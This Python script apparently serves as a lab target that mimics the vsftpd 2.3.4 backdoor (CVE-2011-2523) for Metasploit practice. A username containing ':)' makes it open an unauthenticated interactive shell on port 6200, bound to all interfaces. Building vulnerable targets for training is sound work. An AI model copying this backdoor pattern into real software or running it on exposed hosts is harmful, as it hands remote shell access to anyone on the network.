#!/usr/bin/env python3
"""
Vulnerable vsftpd 2.3.4 Simulator
Simulates the backdoor behavior for educational purposes
CVE-2011-2523
"""

import socket
import subprocess
import sys
import threading
import time
import os
import pty
import select


def forward_io(src_fd, dst_sock):
    try:
        while True:
            data = os.read(src_fd, 1024)
            if not data:
                break
            try:
                dst_sock.sendall(data)
            except Exception:
                break
    except Exception:
        pass


def handle_backdoor_connection(c):
    try:
        pid, master_fd = pty.fork()
        if pid == 0:
            # Child: exec interactive shell
            os.execv('/bin/sh', ['/bin/sh', '-i'])
        else:
            # Parent: bridge between socket and PTY
            # One thread to read from PTY -> socket
            t = threading.Thread(target=forward_io, args=(master_fd, c), daemon=True)
            t.start()

            # Main thread: socket -> PTY
            try:
                while True:
                    r, _, _ = select.select([c], [], [], 0.1)
                    if c in r:
                        data = c.recv(1024)
                        if not data:
                            break
                        os.write(master_fd, data)
            except Exception:
                pass
            finally:
                try:
                    c.close()
                except Exception:
                    pass
                try:
                    os.close(master_fd)
                except Exception:
                    pass
    except Exception as e:
        print(f"[-] Backdoor session error: {e}")


def backdoor_listener():
    """
    Opens a backdoor shell on port 6200
    This simulates the actual backdoor behavior
    """
    print("[*] Backdoor listener starting on port 6200...")
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        s.bind(("0.0.0.0", 6200))
        s.listen(1)
        print("[+] Backdoor listening on port 6200")
        try:
            c, addr = s.accept()
            print(f"[!] Backdoor connection from {addr}")
            handle_backdoor_connection(c)
        except Exception as e:
            print(f"[-] Backdoor error: {e}")
        finally:
            try:
                s.close()
            except Exception:
                pass
                
    except Exception as e:
        print(f"[-] Failed to start backdoor: {e}")


def ftp_server():
    """
    FTP server that triggers the backdoor when username ends with :)
    Compatible with Metasploit vsftpd_234_backdoor module
    """
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        s.bind(("0.0.0.0", 21))
        s.listen(5)
        print("[+] FTP server listening on port 21")
        
        backdoor_started = False
        
        while True:
            c, addr = s.accept()
            print(f"[*] FTP connection from {addr}")
            
            # Send banner
            c.send(b"220 (vsFTPd 2.3.4)\r\n")
            
            # Handle FTP commands
            try:
                saw_backdoor_user = False
                while True:
                    try:
                        data = c.recv(1024)
                        if not data:
                            break
                    except socket.timeout:
                        continue
                    
                    data_str = data.decode('utf-8', errors='ignore').strip()
                    print(f"[*] Received: {data_str}")
                    
                    # Process multiple commands in single packet
                    commands = data_str.split('\r\n')
                    
                    for cmd in commands:
                        if not cmd:
                            continue
                            
                        # Track USER with backdoor suffix first
                        if cmd.upper().startswith("USER") and ":)" in cmd:
                            saw_backdoor_user = True
                            c.send(b"331 Please specify the password.\r\n")
                            
                        elif cmd.upper().startswith("USER"):
                            saw_backdoor_user = False
                            c.send(b"331 Please specify the password.\r\n")
                            
                        elif cmd.upper().startswith("PASS"):
                            if saw_backdoor_user and not backdoor_started:
                                print("[!] BACKDOOR TRIGGERED (on PASS)!")
                                backdoor_thread = threading.Thread(target=backdoor_listener, daemon=True)
                                backdoor_thread.start()
                                backdoor_started = True
                                # Small delay to ensure listener is bound before MSF connects
                                time.sleep(0.5)
                            c.send(b"530 Login incorrect.\r\n")
                            # Don't close connection - important for Metasploit
                            
                        elif cmd.upper().startswith("QUIT"):
                            c.send(b"221 Goodbye.\r\n")
                            c.close()
                            break
                            
                        elif cmd.upper().startswith("HELP"):
                            c.send(b"214 Help OK.\r\n")
                            
                        elif cmd.upper().startswith("SYST"):
                            c.send(b"215 UNIX Type: L8\r\n")
                            
                        elif cmd:  # Only send error for non-empty commands
                            c.send(b"500 Unknown command.\r\n")
                            
            except socket.error as e:
                print(f"[-] Socket error: {e}")
            except Exception as e:
                print(f"[-] Connection error: {e}")
            finally:
                try:
                    c.close()
                except:
                    pass
                
    except Exception as e:
        print(f"[-] FTP server error: {e}")
        sys.exit(1)


if __name__ == "__main__":
    print("="*50)
    print("Starting vulnerable vsFTPd 2.3.4...")
    print("CVE-2011-2523 - Backdoor Vulnerability")
    print("FOR EDUCATIONAL PURPOSES ONLY")
    print("="*50)
    
    try:
        ftp_server()
    except KeyboardInterrupt:
        print("\n[*] Shutting down...")
        sys.exit(0)
